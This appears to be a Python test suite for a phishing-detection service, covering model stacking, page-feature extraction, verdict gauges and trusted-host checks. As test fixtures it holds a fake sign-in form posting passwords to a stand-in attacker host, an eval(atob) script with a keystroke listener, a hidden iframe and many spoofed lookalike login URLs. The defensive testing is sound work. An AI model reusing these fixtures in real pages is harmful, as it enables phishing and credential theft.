import json, math, os, unittest
from unittest import mock
from hyper.analysis import content, content_model as CM, page_features as PF

ST = os.path.join(CM.STACK_DIR, "stacker.json")
FIND = lambda h: (h.split(".")[-2] + "." + h.split(".")[-1] if h.count(".") else h, "")

PAGE = """<html><head><title>Sign in</title></head><body><form action="https://collect.evil-host.top/p.php" method="post">
<input type="text" name="u"><input type="password" name="p"><input type="submit"></form></body></html>"""


class Stacker(unittest.TestCase):
    def test_runtime_matches_training(self):
        d = json.load(open(ST))
        for s in d["parity"]:
            x = s["x"]; r = CM.stack(1 / (1 + math.exp(-x[0])), 1 / (1 + math.exp(-x[1])), dict(zip(PF.FEATURES, x[3:])))
            self.assertAlmostEqual(r["prob_phishing"], s["p"], places=3)

    def test_schema_matches_fuse(self):
        x = json.load(open(ST))["parity"][0]["x"]
        r = CM.stack(.5, .5, dict(zip(PF.FEATURES, x[3:])))
        f = CM.fuse(.5, .5)
        for k in ("prob_phishing", "decision", "prediction_set", "alpha", "contributions"):
            self.assertIn(k, r)
        self.assertTrue({"url", "content"} <= set(r["contributions"]))
        self.assertIn(r["decision"], ("phishing", "legit", "unknown"))
        self.assertIsNone(r["alpha"]); self.assertIn("prediction_set", f)

    def test_missing_inputs_return_none(self):
        x = json.load(open(ST))["parity"][0]["x"]; feats = dict(zip(PF.FEATURES, x[3:]))
        self.assertIsNone(CM.stack(None, .5, feats)); self.assertIsNone(CM.stack(.5, None, feats))
        self.assertIsNone(CM.stack(.5, .5, None)); self.assertIsNone(CM.stack(.5, .5, {"a": 1}))

    def test_content_only_parity_and_no_url_inputs(self):
        d = json.load(open(os.path.join(CM.STACK_DIR, "stacker_content_only.json")))
        self.assertFalse([n for n in d["names"] if "url" in n])
        for s in d["parity"]:
            x = s["x"]; r = CM.stack_content(1 / (1 + math.exp(-x[0])), dict(zip(PF.FEATURES, x[1:])))
            self.assertAlmostEqual(r["prob_phishing"], s["p"], places=3)
        self.assertIsNone(CM.stack_content(None, {})); self.assertIsNone(CM.stack_content(.5, None))

    def test_thresholds_are_ordered(self):
        d = json.load(open(ST)); self.assertLess(d["legit_if_p_below"], d["phishing_if_p_at_least"])

    def test_metadata_records_gate_and_limits(self):
        m = json.load(open(os.path.join(CM.STACK_DIR, "metadata.json")))
        self.assertGreater(m["results"]["stacker_oof"]["roc_auc"], m["results"]["deployed_fusion"]["roc_auc"])
        self.assertTrue(m["limits"])

    def test_end_to_end_page_collects_v2_features(self):
        with mock.patch.object(content, "fetch", return_value=("https://login-bank.example.top/", 200, PAGE, [])):
            out = content.analyze("https://login-bank.example.top/", FIND)
        pf = out.get("page_feats_v2")
        self.assertTrue(pf and set(PF.FEATURES) <= set(pf))
        r = CM.stack(0.7, out["model"]["prob_phishing"], pf)
        self.assertIsNotNone(r); self.assertGreaterEqual(r["prob_phishing"], 0.0)


if __name__ == "__main__":
    unittest.main()


class GaugeBands(unittest.TestCase):
    def test_score_stays_inside_verdict_band(self):
        from hyper.services import url_view as U
        self.assertGreaterEqual(U.gauge_score("Dangerous", 0.5), 75); self.assertLessEqual(U.gauge_score("Safe", 0.9), 29)
        g = U.content_gauge({"status": "unavailable"}); self.assertEqual(g["level"], "Unknown")
        g = U.content_gauge({"status": "ok", "score": 70, "evidence": [], "page_only": {"prob_phishing": 0.2, "decision": "legit"}})
        self.assertEqual(g["level"], "Dangerous")               # strong rule evidence is not hidden by a low model score
        self.assertEqual(U.qr_gauge({"evidence": [{"severity": "high"}], "urls": []})["level"], "Dangerous")
        self.assertEqual(U.qr_gauge({"evidence": [], "urls": ["http://x"]})["level"], "Unknown")


class StaticHtmlAndV3(unittest.TestCase):
    HTML = ('<html><title>Sign in</title><form action="https://evil.top/x.php" method=post><input name=email>'
            '<input type=password></form><iframe src="http://1.2.3.4/a" width=0></iframe>'
            '<script>eval(atob("aGk="));document.addEventListener("keydown",f)</script></html>')

    def _feats(self):
        from bs4 import BeautifulSoup
        from hyper.analysis import page_features as P
        return P, P.extract_static(BeautifulSoup(self.HTML, "html.parser"), self.HTML, "https://x.example.com/",
                                   lambda h: ".".join(h.split(".")[-2:]))

    def test_static_indicators_found_without_running_code(self):
        P, f = self._feats()
        self.assertEqual(f["js_eval_atob"], 1); self.assertEqual(f["iframe_hidden"], 1); self.assertEqual(f["js_keylog_events"], 1)
        self.assertEqual(f["pw_form_has_user_field"], 1)
        self.assertTrue(all(k in f for k in P.EXTRA_FEATURES))
        sev = {s for s, _ in f["indicators"]}
        self.assertIn("high", sev)

    def test_v3_scores_phishing_form_higher_than_plain_page(self):
        from bs4 import BeautifulSoup
        from hyper.analysis import content_model as CM, page_features as P
        self.assertTrue(CM.v3_available())
        reg = lambda h: ".".join(h.split(".")[-2:])
        def score(html, url):
            f = P.extract_static(BeautifulSoup(html, "html.parser"), html, url, reg)
            return CM.predict_v3({k: f[k] for k in P.FEATURES})
        bad = score(self.HTML + "<p>PayPal verify your account password</p>", "https://secure-pp.example.top/")
        ok = score("<html><head><title>Bakery</title><meta name=description content=x></head><body><nav><a href='/a'>A</a><a href='/b'>B</a>"
                   "<a href='/c'>C</a></nav><p>" + "fresh bread daily " * 80 + "</p><footer>© 2026 Bakery <a href='/privacy'>Privacy</a></footer></body></html>",
                   "https://bakery.example.com/")
        self.assertEqual(bad["model_version"], "content-v3.0")
        self.assertGreater(bad["prob_phishing"], ok["prob_phishing"])


class OfficialIdentity(unittest.TestCase):
    def test_hosts(self):
        from hyper.analysis.content import official_identity as oi
        self.assertEqual(oi("https://accounts.google.com/v3/signin/identifier"), "Google")
        self.assertEqual(oi("https://login.microsoftonline.com/common/oauth2"), "Microsoft")
        self.assertEqual(oi("https://www.paypal.com/signin?x=1"), "PayPal")
        self.assertEqual(oi("https://github.com/login"), "GitHub")
        for bad in ("http://accounts.google.com/", "https://accounts.google.com.evil.top/", "https://evil.top/accounts.google.com",
                    "https://sites.google.com/view/x", "https://docs.google.com/forms/d/e/1", "https://user.github.io/", "https://paypal.com.evil.top/",
                    "https://accounts.google.com:8443/", "https://google.com/", "https://login-paypal.com/",
                    "https://accounts.google.com@evil.top/", "https://user:pw@accounts.google.com/", "https://accounts.google.com./",
                    "https://www.google.com/amp/s/evil.top/", "https://www.paypal.com/pp/user-content/x", "https://github.com/evil/repo",
                    "https://www.facebook.com/somepage/posts/1", "https://xn--accounts-google-9nb.com/"):
            self.assertIsNone(oi(bad), bad)

    def test_gauge_safe_only_without_hostile_evidence(self):
        from hyper.services.url_view import content_gauge
        base = {"status": "ok", "score": 10, "trusted_host": "Google", "page_only": {"prob_phishing": 0.377, "decision": "unknown"}, "evidence": []}
        self.assertEqual(content_gauge(base)["level"], "Safe")
        hostile = dict(base, evidence=[{"severity": "high", "type": "external_login_form"}])
        self.assertNotEqual(content_gauge(hostile)["level"], "Safe")
        self.assertEqual(content_gauge(dict(base, page_only={"prob_phishing": 0.95, "decision": "phishing"}))["level"], "Safe")  # the model cannot judge official sign-in pages


class TrustDecision(unittest.TestCase):
    def test_all_conditions(self):
        from hyper.analysis.content import trust_decision as td
        g = "https://accounts.google.com/v3/signin/identifier"
        self.assertEqual(td(g, g, [], 10), "Google")
        self.assertEqual(td(g, None, [{"severity": "medium"}], 29), "Google")
        self.assertIsNone(td(g, "https://evil.top/login", [], 0))                   # JavaScript navigated away from the official endpoint
        self.assertIsNone(td(g, "https://login.live.com/", [], 0))                  # ... or to another brand
        self.assertIsNone(td(g, g, [{"severity": "high"}], 10))                     # hostile evidence in code or behaviour
        self.assertIsNone(td(g, g, [], 30))
        self.assertIsNone(td("https://evil.top/", None, [], 0))


class BlockedAndNoCapture(unittest.TestCase):
    def test_blocked_page_is_unknown_not_safe(self):
        from hyper.services.url_view import content_gauge
        c = {"status": "ok", "score": 0, "evidence": [], "facts": {"blocked_page": True},
             "page_only": {"prob_phishing": 0.002, "decision": "legit"}}
        self.assertEqual(content_gauge(c)["level"], "Unknown")

    def test_clone_without_any_capture_is_suspicious_not_dangerous(self):
        from hyper.services.url_view import content_gauge
        c = {"status": "ok", "score": 10, "evidence": [{"severity": "low"}], "facts": {"n_password": 0, "n_forms": 0},
             "page_only": {"prob_phishing": 0.917, "decision": "phishing"}}
        self.assertEqual(content_gauge(c)["level"], "Suspicious")
        c["facts"] = {"n_password": 1, "n_forms": 1}
        self.assertEqual(content_gauge(c)["level"], "Dangerous")

    def test_block_regex(self):
        from hyper.analysis.content import BLOCK_PAGE_RE
        self.assertTrue(BLOCK_PAGE_RE.search("your request has been blocked. this could be due to several reasons"))
        self.assertFalse(BLOCK_PAGE_RE.search("welcome to our shop"))


class ResilientFetch(unittest.TestCase):
    BLOCK = "<html><body>Your request has been blocked. This could be due to several reasons.</body></html>"
    REAL = "<html lang=en><head><title>Shop</title></head><body><nav><a href='/'>Home</a></nav>" + "<p>Good products at fair prices for everyone. </p>" * 40 + "</body></html>"

    def run_case(self, first, second, archive):
        from unittest import mock
        from hyper.analysis import content
        url = "https://shop.example/"
        calls = []

        def fake_fetch(u, html_only=False, headers=None):
            calls.append(bool(headers))
            c, h = second if headers else first
            return u, c, h, [{"url": u, "status": c}]
        with mock.patch.object(content, "fetch", fake_fetch), mock.patch.object(content, "_wayback", return_value=archive):
            return content.analyze(url, lambda h: ".".join(h.split(".")[-2:])), calls

    def test_browser_headers_retry_succeeds(self):
        r, calls = self.run_case((403, self.BLOCK), (200, self.REAL), None)
        self.assertEqual(r["status"], "ok"); self.assertEqual(r["facts"]["fetched_via"], "browser-headers"); self.assertEqual(calls, [False, True])

    def test_archive_used_and_disclosed_and_never_trusted(self):
        r, _ = self.run_case((403, self.BLOCK), (403, self.BLOCK), ("https://web.archive.org/web/2024id_/https://shop.example/", 200, self.REAL, "2024-05-01"))
        self.assertEqual(r["status"], "ok"); self.assertEqual(r["facts"]["fetched_via"], "archive"); self.assertEqual(r["facts"]["archive_date"], "2024-05-01")
        self.assertIn("archived_copy", {e["type"] for e in r["evidence"]}); self.assertNotIn("trusted_host", r)

    def test_fully_blocked_is_not_a_verdict(self):
        r, _ = self.run_case((200, self.BLOCK), (200, self.BLOCK), None)
        self.assertEqual(r["status"], "blocked")
        from hyper.services.url_view import content_gauge
        self.assertEqual(content_gauge(r)["level"], "Unknown")


class CombinedAssessment(unittest.TestCase):
    def A(self, c, V, rep):
        from hyper.services.url_view import content_gauge, combined_assessment
        G = content_gauge(c)
        return G, combined_assessment(c, G, V, rep)

    SAFE_V = {"level": "Safe", "score": 1}

    def test_stored_microsoft_block_page_is_not_content_and_not_safe_content(self):
        c = {"status": "ok", "score": 0, "evidence": [], "facts": {"title": "Your request has been blocked. This could be due to several reasons.", "text_chars": 90},
             "page_only": {"prob_phishing": 0.002, "decision": "legit"}}
        G, A = self.A(c, self.SAFE_V, True)
        self.assertTrue(G["blocked"]); self.assertEqual(G["level"], "Unknown"); self.assertIsNone(G["prob"])
        self.assertFalse(A["content_checked"]); self.assertTrue(A["missing"]); self.assertIn("المحتوى لم يُفحص", A["why"])

    def test_block_page_on_unknown_domain_stays_unknown(self):
        c = {"status": "ok", "score": 0, "evidence": [], "facts": {"blocked_page": True}, "page_only": {"prob_phishing": 0.01, "decision": "legit"}}
        self.assertEqual(self.A(c, self.SAFE_V, False)[1]["level"], "Unknown")

    def test_reputable_domain_with_abstaining_content_and_no_hostile_evidence(self):
        c = {"status": "ok", "score": 0, "evidence": [], "facts": {"title": "Google", "text_chars": 900}, "page_only": {"prob_phishing": 0.22, "decision": "unknown"}}
        G, A = self.A(c, self.SAFE_V, True)
        self.assertEqual(G["level"], "Unknown"); self.assertEqual(A["level"], "Safe"); self.assertIn("السمعة", A["why"])

    def test_unknown_domain_with_abstaining_content_is_not_safe(self):
        c = {"status": "ok", "score": 0, "evidence": [], "facts": {"title": "Shop", "text_chars": 900}, "page_only": {"prob_phishing": 0.22, "decision": "unknown"}}
        self.assertEqual(self.A(c, self.SAFE_V, False)[1]["level"], "Unknown")

    def test_reputation_never_overrides_hostile_page_evidence(self):
        c = {"status": "ok", "score": 70, "evidence": [{"severity": "high"}, {"severity": "critical"}], "facts": {"title": "x", "text_chars": 900, "n_password": 1, "n_forms": 1},
             "page_only": {"prob_phishing": 0.9, "decision": "phishing"}}
        G, A = self.A(c, self.SAFE_V, True)
        self.assertEqual(A["level"], "Dangerous")

    def test_clean_content_is_safe(self):
        c = {"status": "ok", "score": 0, "evidence": [], "facts": {"title": "Cloudflare", "text_chars": 5000}, "page_only": {"prob_phishing": 0.005, "decision": "legit"}}
        G, A = self.A(c, self.SAFE_V, True)
        self.assertEqual(A["level"], "Safe"); self.assertTrue(A["content_checked"])
